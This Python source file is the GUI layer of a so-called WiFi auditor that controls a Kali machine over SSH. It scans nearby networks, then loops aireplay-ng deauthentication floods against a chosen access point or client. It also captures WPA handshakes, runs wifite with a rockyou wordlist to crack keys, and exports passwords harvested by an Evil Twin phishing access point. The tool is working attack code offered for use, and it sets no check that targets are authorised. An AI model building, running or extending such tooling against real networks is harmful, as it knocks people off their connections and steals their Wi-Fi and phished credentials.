"""
ACK WiFi Auditor - GUI 入口
现代浅色窗口界面，复用原有 SSH/攻击逻辑
所有耗时操作放后台线程，前端轮询进度，不卡窗口
"""
import webview
import sys
import os
import threading

# === 关键：windowed 打包后无控制台，core 模块大量 print() 会崩 ===
# 把 stdout/stderr 重定向到空设备，防止 print 抛 AttributeError
import io
_devnull = io.StringIO()
if sys.stdout is None:
    sys.stdout = _devnull
if sys.stderr is None:
    sys.stderr = _devnull

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import ACK_Kali_WiFi_Auditor as core

window = None
log_window = None
state_lock = threading.Lock()

task_state = {
    "connect": {"running": False, "done": False, "ok": False, "message": "", "progress": ""},
    "scan":    {"running": False, "done": False, "ok": False, "message": "", "rows": "", "progress": "", "log": ""},
    "wifite":  {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
    "deauth":  {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
    "handshake": {"running": False, "done": False, "ok": False, "message": "", "progress": "", "log": ""},
}
stop_flags = {"scan": False, "wifite": False, "deauth": False, "handshake": False}

# 任务互斥锁：同一时刻只能跑一个任务
active_task = {"name": "", "since": 0}
def _try_acquire(name):
    """尝试获取任务锁。成功返回 True，失败返回 False 并说明占用者"""
    import time as _t
    if active_task["name"]:
        # 检查是否超时卡死（超过 600s 自动释放）
        if _t.time() - active_task["since"] < 600:
            return active_task["name"]
    active_task["name"] = name
    active_task["since"] = _t.time()
    return None

def _release(name):
    if active_task["name"] == name:
        active_task["name"] = ""
        active_task["since"] = 0


def set_state(key, **kw):
    with state_lock:
        task_state[key].update(kw)


def get_state(key):
    with state_lock:
        return dict(task_state[key])


class Api:
    def minimize(self):
        if window: window.minimize()

    def close(self):
        if window: window.destroy()

    # ---- 连接 ----
    def connect_kali_auto(self):
        if task_state["connect"]["running"]:
            return "already"
        set_state("connect", running=True, done=False, ok=False, message="", progress="正在启动探测线程...")

        def worker():
            try:
                set_state("connect", progress="正在识别本机 VMware 网段...")
                import io
                from contextlib import redirect_stdout
                buf = io.StringIO()
                with redirect_stdout(buf):
                    host = core.discover_kali_host()
                if not host:
                    set_state("connect", running=False, done=True, ok=False,
                              message="自动探测失败：网段内没找到开 22 端口的 Kali。\n可尝试手动输入地址。",
                              progress="探测完成")
                    return
                set_state("connect", progress=f"发现 Kali：{host}，正在 SSH 登录...")
                ok, info = core.gui_connect(host)
                if ok:
                    set_state("connect", running=False, done=True, ok=True,
                              message=f"[成功] 已连接 {host}\n{info}", progress="连接成功")
                else:
                    set_state("connect", running=False, done=True, ok=False,
                              message=f"SSH 登录失败（{host}）：{info}", progress="登录失败")
            except Exception as e:
                set_state("connect", running=False, done=True, ok=False, message=f"异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def connect_kali_manual(self, ip):
        if task_state["connect"]["running"]:
            return "already"
        ip = (ip or "").strip()
        if not ip:
            return "empty"
        set_state("connect", running=True, done=False, ok=False, message="", progress=f"正在连接 {ip}...")

        def worker():
            try:
                ok, info = core.gui_connect(ip)
                if ok:
                    set_state("connect", running=False, done=True, ok=True,
                              message=f"[成功] 已连接 {ip}\n{info}", progress="连接成功")
                else:
                    set_state("connect", running=False, done=True, ok=False,
                              message=f"连接失败：{ip}\n{info}", progress="连接失败")
            except Exception as e:
                set_state("connect", running=False, done=True, ok=False, message=f"异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def get_connect_state(self):
        s = get_state("connect")
        s["connected"] = core.ssh_connected
        return s

    def disconnect_kali(self):
        core.disconnect_kali()
        set_state("connect", running=False, done=False, ok=False, message="已断开", progress="")
        return "ok"

    # ---- 扫描 ----
    @staticmethod
    def _render_scan_rows(nets):
        """把 wifi_networks 列表渲染成表格行 HTML（供实时流式刷新）"""
        rows = ""
        for n in nets:
            ssid = (n.get('ssid') or '').replace('"', '&quot;').replace("'", "\\'")
            bssid = (n.get('bssid') or '').replace('"', '&quot;')
            ch = n.get('channel', '')
            rows += (
                f"<tr style='cursor:pointer' onclick='pickTarget(\"{ssid}\",\"{bssid}\",\"{ch}\")'>"
                f"<td>{n.get('ssid','')}</td>"
                f"<td>{n.get('band','')}</td>"
                f"<td>{ch}</td>"
                f"<td>{n.get('signal','')}</td>"
                f"<td>{n.get('security','')}</td></tr>"
            )
        return rows

    def scan_wifi(self, mode="standard"):
        if task_state["scan"]["running"]:
            return "already"
        if not core.ssh_connected:
            return "not_connected"
        # 任务互斥
        occupied = _try_acquire("scan")
        if occupied:
            return f"busy:{occupied}"
        mode_name = {"quick": "快速(25秒)", "standard": "标准(45秒)",
                     "deep": "深度(分频段两轮)", "active": "主动(iw scan)"}.get(mode, mode)
        set_state("scan", running=True, done=False, ok=False, message="", rows="",
                  progress=f"{mode_name}：正在检测网卡并开启监听...")

        def worker():
            try:
                # 步骤1：确保网卡+监听（带诊断反馈）
                set_state("scan", progress=f"{mode_name}：检测 USB 网卡...")
                ok = core.ensure_adapter_and_monitor()
                if not ok:
                    set_state("scan", running=False, done=True, ok=False,
                              message="监听网卡未就绪。请确认 Kali 已插好 USB 网卡（如 RTL8812AU），并在 CLI 版跑过一次扫描。",
                              progress="网卡失败")
                    return
                mon = core.monitor_interface or "?"
                set_state("scan", progress=f"{mode_name}：网卡 {mon} 已就绪，验证监听模式...")

                # 步骤1.5：诊断 - 验证网卡确实在监听模式（CLI 能扫，GUI 不能的最大嫌疑）
                try:
                    _, iw_out, _ = core.execute_remote(f"iw dev {mon} info 2>&1", timeout=10)
                    if "type monitor" not in (iw_out or ""):
                        # 网卡不在监听模式，尝试强制切换
                        set_state("scan", progress=f"{mode_name}：网卡 {mon} 不在监听模式，强制切换...")
                        core.execute_remote(f"sudo airmon-ng start {mon} 2>&1", True, timeout=30)
                        _, iw_out2, _ = core.execute_remote(f"iw dev {mon} info 2>&1", timeout=10)
                        if "type monitor" not in (iw_out2 or ""):
                            set_state("scan", running=False, done=True, ok=False,
                                      message=f"网卡 {mon} 无法进入监听模式。\niw dev 输出：\n{iw_out or ''}\n\n请在 Kali 终端手动执行：sudo airmon-ng check kill && sudo airmon-ng start {mon}",
                                      progress="监听模式失败")
                            return
                except Exception as e:
                    set_state("scan", running=False, done=True, ok=False,
                              message=f"验证监听模式异常：{e}", progress="验证失败")
                    return

                set_state("scan", progress=f"{mode_name}：网卡 {mon} 已确认监听模式，开始扫描...")

                # 步骤2：airodump-ng 后台跑，主线程每 3 秒读 CSV 实时更新
                import time as _time
                duration_map = {"quick": 25, "standard": 45, "deep": 30, "active": 25}
                band_map = {"quick": "abg", "standard": "abg", "deep": "bg", "active": "abg"}
                duration = duration_map.get(mode, 25)
                band = band_map.get(mode, "abg")

                prefix = f"{core.WORK_DIR}/scan"
                # 彻底清理：杀所有残留 airodump-ng，等 2 秒确保端口释放
                core.execute_remote("pkill -9 -f airodump-ng 2>/dev/null; sleep 1", True, timeout=15)
                core.execute_remote(f"rm -f {prefix}-*.csv {prefix}-*.cap", True, timeout=20)
                core.wifi_networks = []  # 清空，准备流式填充

                # 后台启动 airodump-ng（sudo 下 $! 取不到 PID，用 pgrep 找）
                cmd = (f"cd {core.WORK_DIR} && timeout -s INT {duration} "
                       f"airodump-ng --band {band} --write-interval 5 --output-format csv "
                       f"-w scan {mon}")
                log_file = f"{core.WORK_DIR}/logs/scan_airodump.log"
                wrapped = f"nohup bash -c \"{cmd}\" > {log_file} 2>&1 &"
                core.execute_remote(wrapped, True, timeout=15)
                # 等 3 秒让 airodump-ng 启动并第一次写 CSV
                __import__('time').sleep(3)

                # 验证 airodump-ng 是否真的在跑
                _, ps_check, _ = core.execute_remote("pgrep -f airodump-ng | head -1", timeout=5)
                if not ps_check.strip():
                    # airodump-ng 没启动成功，读日志报错
                    _, err_log, _ = core.execute_remote(f"cat {log_file} 2>&1", timeout=5)
                    set_state("scan", running=False, done=True, ok=False,
                              message=f"airodump-ng 启动失败。\n\n--- 日志 ---\n{err_log or '(空)'}",
                              progress="启动失败")
                    return

                # 主线程每 3 秒读一次 CSV，实时更新 wifi_networks
                # 不依赖 PID 检查，跑够 duration 秒就停
                start_time = _time.time()
                while True:
                    if stop_flags.get("scan"):
                        break
                    elapsed = int(_time.time() - start_time)
                    if elapsed >= duration:
                        break
                    # 读所有 CSV 文件
                    _, all_csv, _ = core.execute_remote(f"cat {prefix}-*.csv 2>/dev/null", timeout=10)
                    if all_csv:
                        fresh = core.parse_airodump_csv(all_csv)
                        for item in fresh:
                            item["clients"] = str(core.count_clients(all_csv, item["bssid"]))
                        core.wifi_networks = core.merge_scan_results(fresh) if fresh else []
                    count = len(core.wifi_networks)
                    set_state("scan", progress=f"{mode_name}：已发现 {count} 个网络... ({elapsed}s/{duration}s)")
                    _time.sleep(3)

                # 停止 airodump-ng
                core.execute_remote("pkill -f airodump-ng", True, timeout=10)

                # 最终直接用流式积累的 core.wifi_networks（不重新读 CSV，避免被 kill 截断）
                # 再尝试补读一次 CSV 看有没有新数据
                _, all_csv, _ = core.execute_remote(f"cat {prefix}-*.csv 2>/dev/null", timeout=15)
                fresh = core.parse_airodump_csv(all_csv or "")
                if fresh:
                    for item in fresh:
                        item["clients"] = str(core.count_clients(all_csv or "", item["bssid"]))
                    # 合并到已有的，而不是覆盖
                    existing_bssids = {n["bssid"] for n in core.wifi_networks}
                    for item in fresh:
                        if item["bssid"] not in existing_bssids:
                            core.wifi_networks.append(item)
                nets = list(core.wifi_networks)

                # 步骤2.5：诊断 - 如果扫到 0 个
                if not nets:
                    try:
                        _, ls_out, _ = core.execute_remote(f"ls -la {core.WORK_DIR}/scan-* 2>&1", timeout=10)
                        _, head_csv, _ = core.execute_remote(f"head -30 {core.WORK_DIR}/scan-01.csv 2>&1", timeout=10)
                        diag = "=== 诊断信息 ===\n"
                        diag += f"网卡: {mon}  频段: {band}  时长: {duration}s\n"
                        diag += f"--- airodump stdout 尾部 ---\n{(out or '')[-400:]}\n\n"
                        diag += f"--- CSV 文件列表 ---\n{ls_out or '(空)'}\n\n"
                        diag += f"--- scan-01.csv 前30行 ---\n{head_csv or '(空)'}\n"
                        set_state("scan", running=False, done=True, ok=False,
                                  message=f"扫描完成但未发现任何 Wi-Fi。\n\n{diag}",
                                  progress="0 个网络")
                        return
                    except Exception:
                        pass

                # 步骤3：收尾渲染
                rows = self._render_scan_rows(nets)
                set_state("scan", running=False, done=True, ok=True,
                          rows=rows, progress=f"扫描完成，共 {len(nets)} 个网络")
            except Exception as e:
                import traceback
                tb = traceback.format_exc()
                set_state("scan", running=False, done=True, ok=False,
                          message=f"扫描异常：{e}\n\n{tb[-500:]}", progress="出错")
            finally:
                _release("scan")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def get_scan_state(self):
        """返回扫描状态 + 当前 wifi_networks 快照，前端据此做流式渲染"""
        s = get_state("scan")
        try:
            # running 中也把当前已采集的列表实时返回，前端边扫边渲染
            nets = list(core.wifi_networks or [])
        except Exception:
            nets = []
        s["live_rows"] = self._render_scan_rows(nets)
        s["live_count"] = len(nets)
        return s

    def stop_scan(self):
        """优雅停止扫描：标记 flag，worker 结束后输出已采集数据"""
        stop_flags["scan"] = True
        return "stopping"

    # ---- 攻击：deauth 踢设备 ----
    def start_deauth(self, bssid, channel, client_mac="", duration=0):
        """启动 deauth 攻击。duration=0 表示持续直到手动停止。"""
        if not core.ssh_connected:
            return "not_connected"
        if not core.monitor_interface:
            return "no_monitor"
        occupied = _try_acquire("deauth")
        if occupied:
            return f"busy:{occupied}"

        set_state("deauth", running=True, done=False, ok=False, message="", progress="启动 deauth...",
                  log="")

        def worker():
            try:
                mon = core.monitor_interface
                # 锁定信道
                if not core.lock_channel(channel):
                    set_state("deauth", running=False, done=True, ok=False,
                              message=f"锁定信道 {channel} 失败", progress="失败")
                    return

                set_state("deauth", progress=f"信道 {channel} 已锁定，启动 aireplay-ng...")

                # 构造 aireplay-ng 命令（用有限次数，避免 timeout 杀进程丢输出）
                args = f"-0 5 -D -a {bssid}"
                if client_mac:
                    args += f" -c {client_mac}"

                # 直接同步跑 aireplay-ng，每次发 5 个就退出，循环直到停止
                total_sent = 0
                start_time = __import__('time').time()
                core.execute_remote("pkill -f aireplay-ng 2>/dev/null", True, timeout=10)

                while not stop_flags.get("deauth"):
                    if duration and (__import__('time').time() - start_time) >= duration:
                        break
                    # 跑一轮 aireplay-ng（发 5 个 deauth 帧）
                    cmd = f"aireplay-ng {args} {mon} 2>&1"
                    rc, out, err = core.execute_remote(cmd, True, timeout=15)
                    sent = (out or "").count("Sending")
                    total_sent += sent
                    elapsed = int(__import__('time').time() - start_time)
                    set_state("deauth",
                              progress=f"已持续 {elapsed}s ｜ 本轮发送 {sent} 组 ｜ 累计 {total_sent} 组",
                              log=(out or "")[-400:])

                # 停止
                core.execute_remote("pkill -f aireplay-ng 2>/dev/null", True, timeout=10)
                set_state("deauth", running=False, done=True, ok=True,
                          message=f"deauth 已停止。共发送 {total_sent} 组帧。",
                          progress=f"完成，发送 {total_sent} 组")
            except Exception as e:
                import traceback
                set_state("deauth", running=False, done=True, ok=False,
                          message=f"deauth 异常：{e}\n{traceback.format_exc()[-300:]}", progress="出错")
            finally:
                _release("deauth")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_deauth(self):
        stop_flags["deauth"] = True
        return "stopping"

    def get_deauth_state(self):
        return get_state("deauth")

    # ---- 攻击：抓握手包 ----
    def start_handshake(self, bssid, channel):
        """启动抓握手包攻击。"""
        if not core.ssh_connected:
            return "not_connected"
        if not core.monitor_interface:
            return "no_monitor"
        occupied = _try_acquire("handshake")
        if occupied:
            return f"busy:{occupied}"

        set_state("handshake", running=True, done=False, ok=False, message="", progress="启动抓包...",
                  log="")

        def worker():
            try:
                mon = core.monitor_interface
                if not core.lock_channel(channel):
                    set_state("handshake", running=False, done=True, ok=False,
                              message=f"锁定信道 {channel} 失败", progress="失败")
                    return

                set_state("handshake", progress=f"信道 {channel} 已锁定，启动 airodump-ng 抓包...")

                cap_prefix = f"{core.WORK_DIR}/hs/handshake"
                core.execute_remote(f"pkill -f airodump-ng 2>/dev/null", True, timeout=10)
                core.execute_remote(f"rm -f {cap_prefix}-*", True, timeout=10)

                # airodump-ng 抓指定 BSSID 的握手包
                log_file = f"{core.WORK_DIR}/logs/handshake.log"
                cmd = (f"airodump-ng --bssid {bssid} --channel {channel} "
                       f"--write {cap_prefix} --output-format pcap {mon}")

                wrapped = f"nohup bash -c \"{cmd}\" > {log_file} 2>&1 & echo PID=$!"
                rc, out, err = core.execute_remote(wrapped, True, timeout=15)
                pid = ""
                for line in (out or "").splitlines():
                    if "PID=" in line:
                        pid = line.split("=")[-1].strip()
                        break
                if not pid:
                    _, pgrep_out, _ = core.execute_remote("pgrep -f airodump-ng | head -1", timeout=5)
                    pid = (pgrep_out or "").strip().splitlines()[-1].strip() if pgrep_out.strip() else ""

                if not pid.isdigit():
                    set_state("handshake", running=False, done=True, ok=False,
                              message=f"启动 airodump-ng 失败：{err or out}", progress="失败")
                    return

                set_state("handshake", progress=f"抓包运行中 (PID {pid})，等待握手包...")

                # 实时检测握手包是否抓到
                start_time = __import__('time').time()
                while True:
                    if stop_flags.get("handshake"):
                        break
                    elapsed = int(__import__('time').time() - start_time)
                    # 检查 cap 文件里有没有 EAPOL
                    _, cap_check, _ = core.execute_remote(
                        f"tcpdump -r {cap_prefix}-01.cap 2>/dev/null | grep -c EAPOL || echo 0", timeout=10)
                    eapol_count = (cap_check or "0").strip()
                    _, log_tail, _ = core.execute_remote(f"tail -3 {log_file} 2>/dev/null", timeout=5)

                    if eapol_count and int(eapol_count) > 0:
                        set_state("handshake",
                                  progress=f"已抓到 {eapol_count} 个 EAPOL 握手包！({elapsed}s)",
                                  log=(log_tail or "")[-500:])
                        # 抓到了，再 deauth 一下确保完整
                        break

                    set_state("handshake",
                              progress=f"等待握手包... ({elapsed}s) EAPOL: {eapol_count}",
                              log=(log_tail or "")[-500:])
                    __import__('time').sleep(3)

                # 停止抓包
                core.execute_remote(f"kill {pid} 2>/dev/null; pkill -f airodump-ng 2>/dev/null", True, timeout=10)

                # 检查结果
                _, cap_final, _ = core.execute_remote(f"ls -la {cap_prefix}-* 2>&1", timeout=5)
                set_state("handshake", running=False, done=True, ok=True,
                          message=f"抓包结束。\n\n--- 文件 ---\n{cap_final}\n\n--- 日志 ---\n{log_tail or ''}",
                          progress="完成")
            except Exception as e:
                import traceback
                set_state("handshake", running=False, done=True, ok=False,
                          message=f"抓包异常：{e}\n{traceback.format_exc()[-300:]}", progress="出错")
            finally:
                _release("handshake")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_handshake(self):
        stop_flags["handshake"] = True
        return "stopping"

    def get_handshake_state(self):
        return get_state("handshake")

    def clear_scan(self):
        try:
            core.gui_clear_scan()
            return "ok"
        except Exception as e:
            return str(e)

    # ---- wifite2 全自动 ----
    def start_wifite(self, minutes=20):
        if task_state["wifite"]["running"]:
            return "already"
        if not core.ssh_connected:
            return "not_connected"
        occupied = _try_acquire("wifite")
        if occupied:
            return f"busy:{occupied}"
        stop_flags["wifite"] = False
        set_state("wifite", running=True, done=False, ok=False,
                  message="", progress=f"启动 wifite2，运行 {minutes} 分钟...")

        def worker():
            try:
                if not core.ensure_adapter_and_monitor():
                    set_state("wifite", running=False, done=True, ok=False,
                              message="监听网卡未就绪", progress="失败")
                    return
                set_state("wifite", progress="启动 wifite2 扫描所有网络...")
                # 后台跑，循环读日志
                cmd = (f"cd {core.WORK_DIR} && "
                       f"script -qec \"wifite --dict /usr/share/wordlists/rockyou.txt "
                       f"--kill -mac -p 90\" /dev/null 2>&1")
                core.execute_remote("pkill -f wifite", True, timeout=10)
                _, out, err = core.execute_remote(cmd, True, timeout=int(minutes) * 60)
                # 结束后读已采集的破解结果
                _, cracked, _ = core.execute_remote(
                    "cat /root/.wifite/cracked.json 2>/dev/null; "
                    "ls -la /root/.wifite/ 2>/dev/null", timeout=10)
                tail = (out or "")[-1500:]
                msg = "=== wifite2 运行结束 ===\n\n"
                msg += "--- 已采集数据 ---\n"
                msg += (cracked or "（暂无破解结果）") + "\n\n--- 运行日志尾部 ---\n"
                msg += tail
                set_state("wifite", running=False, done=True, ok=True,
                          message=msg, progress="运行结束")
            except Exception as e:
                set_state("wifite", running=False, done=True, ok=False,
                          message=f"wifite 异常：{e}", progress="出错")
            finally:
                _release("wifite")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_wifite(self):
        """优雅停止 wifite：杀进程后输出已采集数据"""
        stop_flags["wifite"] = True
        try:
            core.execute_remote("pkill -INT wifite", True, timeout=10)
        except Exception:
            pass
        set_state("wifite", progress="正在停止并保存已采集数据...")
        return "stopping"

    def get_wifite_state(self):
        return get_state("wifite")

    # ---- 日志窗口控制 ----
    def open_log_window(self, title="实时日志"):
        """聚焦/显示已预创建的日志窗口"""
        global log_window
        try:
            if log_window:
                log_window.show()
                log_window.raise_()
            return "ok"
        except Exception as e:
            return f"error:{e}"

    def push_log(self, text):
        """往日志窗口推一行文本"""
        try:
            if log_window:
                log_window.evaluate_js(f"appendLog({__import__('json').dumps(text)})")
            return "ok"
        except Exception:
            return "ok"

    def get_active_task(self):
        """返回当前占用的任务名，空表示空闲"""
        return active_task["name"]

    # ---- 导出（原生保存对话框） ----
    def _save_dialog(self, title, default_name, file_types):
        """弹原生保存对话框，返回用户选的路径，取消返回 None。"""
        if not window:
            return None
        result = window.create_file_dialog(
            webview.SAVE_DIALOG,
            save_filename=default_name,
            file_types=file_types,
        )
        # pywebview 返回 list 或 str
        if isinstance(result, list):
            return result[0] if result else None
        return result

    def export_scan_csv(self):
        """导出扫描结果为 CSV。"""
        import csv, io
        nets = core.wifi_networks
        if not nets:
            return "no_data"
        path = self._save_dialog(
            "导出扫描结果", "wifi_scan.csv",
            [("CSV 文件", "*.csv"), ("所有文件", "*.*")])
        if not path:
            return "cancelled"
        try:
            buf = io.StringIO()
            w = csv.writer(buf)
            w.writerow(["SSID", "BSSID", "频段", "信道", "信号", "加密", "客户端数"])
            for n in nets:
                w.writerow([n.get("ssid",""), n.get("bssid",""), n.get("band",""),
                            n.get("channel",""), n.get("signal",""),
                            n.get("security",""), n.get("clients","0")])
            with open(path, "w", encoding="utf-8-sig", newline="") as f:
                f.write(buf.getvalue())
            return f"ok:{path}:{len(nets)}"
        except Exception as e:
            return f"error:{e}"

    def export_capture_csv(self):
        """导出 Evil Twin 捕获凭证为 CSV（从 Kali 拉取）。"""
        import csv, io
        if not core.ssh_connected:
            return "not_connected"
        _, text, _ = core.execute_remote(f"cat {core.WORK_DIR}/evil/creds.txt 2>/dev/null", timeout=10)
        rows = []
        for line in (text or "").splitlines():
            parts = line.split("\t")
            if len(parts) >= 2:
                rows.append(parts)
        if not rows:
            return "no_data"
        path = self._save_dialog(
            "导出捕获凭证", "evil_twin_creds.csv",
            [("CSV 文件", "*.csv"), ("所有文件", "*.*")])
        if not path:
            return "cancelled"
        try:
            buf = io.StringIO()
            w = csv.writer(buf)
            w.writerow(["时间", "客户端IP", "密码"])
            for r in rows:
                w.writerow(r)
            with open(path, "w", encoding="utf-8-sig", newline="") as f:
                f.write(buf.getvalue())
            return f"ok:{path}:{len(rows)}"
        except Exception as e:
            return f"error:{e}"

    def export_wifite_json(self):
        """导出 wifite 破解结果为结构化 JSON。"""
        import json
        if not core.ssh_connected:
            return "not_connected"
        _, text, _ = core.execute_remote(
            "cat /root/.wifite/cracked.json 2>/dev/null", timeout=10)
        if not text or "No such file" in text:
            return "no_data"
        path = self._save_dialog(
            "导出破解结果", "wifite_cracked.json",
            [("JSON 文件", "*.json"), ("所有文件", "*.*")])
        if not path:
            return "cancelled"
        try:
            with open(path, "w", encoding="utf-8") as f:
                f.write(text)
            return f"ok:{path}"
        except Exception as e:
            return f"error:{e}"


def _center_window_hwnd(win, w, h):
    """窗口 shown 后用 Win32 API 强制居中。
    不依赖 win.hwnd（CEF/EdgeChromium 后端不一定暴露），
    用 EnumWindows 按进程 PID 找到主窗口最稳。"""
    try:
        import ctypes
        from ctypes import wintypes
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32

        # 1) 优先用 pywebview 暴露的 hwnd
        hwnd = None
        try:
            hwnd = win.hwnd
        except Exception:
            hwnd = None

        # 2) 兜底：EnumWindows 找本进程的可见顶层窗口
        if not hwnd:
            pid = kernel32.GetCurrentProcessId()
            found = []

            @ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HWND, wintypes.LPARAM)
            def enum_cb(h, lparam):
                # 只看可见、有标题栏的顶层窗口
                if not user32.IsWindowVisible(h):
                    return True
                wpid = wintypes.DWORD()
                user32.GetWindowThreadProcessId(h, ctypes.byref(wpid))
                if wpid.value != pid:
                    return True
                # 排除隐藏的工具窗口：必须有 WS_CAPTION
                style = user32.GetWindowLongW(h, -16)  # GWL_STYLE
                if not (style & 0x00C00000):  # WS_CAPTION
                    return True
                found.append(h)
                return True

            user32.EnumWindows(enum_cb, 0)
            if found:
                hwnd = found[0]

        if not hwnd:
            return

        # 3) 取主显示器分辨率
        sw = user32.GetSystemMetrics(0)
        sh = user32.GetSystemMetrics(1)

        # 4) 取窗口实际矩形
        rect = wintypes.RECT()
        user32.GetWindowRect(hwnd, ctypes.byref(rect))
        real_w = rect.right - rect.left
        real_h = rect.bottom - rect.top

        x = (sw - real_w) // 2
        y = (sh - real_h) // 2
        if y < 0:
            y = 0

        # SWP_NOSIZE | SWP_NOZORDER | SWP_NOACTIVATE
        user32.SetWindowPos(hwnd, 0, int(x), int(y), 0, 0, 0x0001 | 0x0004 | 0x0010)
    except Exception:
        pass


def main():
    global window, log_window
    api = Api()

    w, h = 1080, 720

    window = webview.create_window(
        "ACK WiFi Auditor",
        os.path.join(os.path.dirname(os.path.abspath(__file__)), "gui", "index.html"),
        js_api=api,
        width=w, height=h,
        min_size=(900, 600),
        frameless=False,
    )

    # shown 事件触发后再强制居中（DPI 缩放 / 多显示器 / pywebview 默认摆位全踩过）
    window.events.shown += lambda: _center_window_hwnd(window, w, h)

    # 预创建日志窗口（启动后立即隐藏，需要时 show）
    log_window = webview.create_window(
        "实时日志",
        os.path.join(os.path.dirname(os.path.abspath(__file__)), "gui", "log.html"),
        js_api=api,
        width=700, height=500,
        x=200, y=200,
        min_size=(500, 300),
        frameless=False,
    )
    log_window.events.shown += lambda: log_window.hide()

    webview.start(debug=False)


if __name__ == "__main__":
    main()
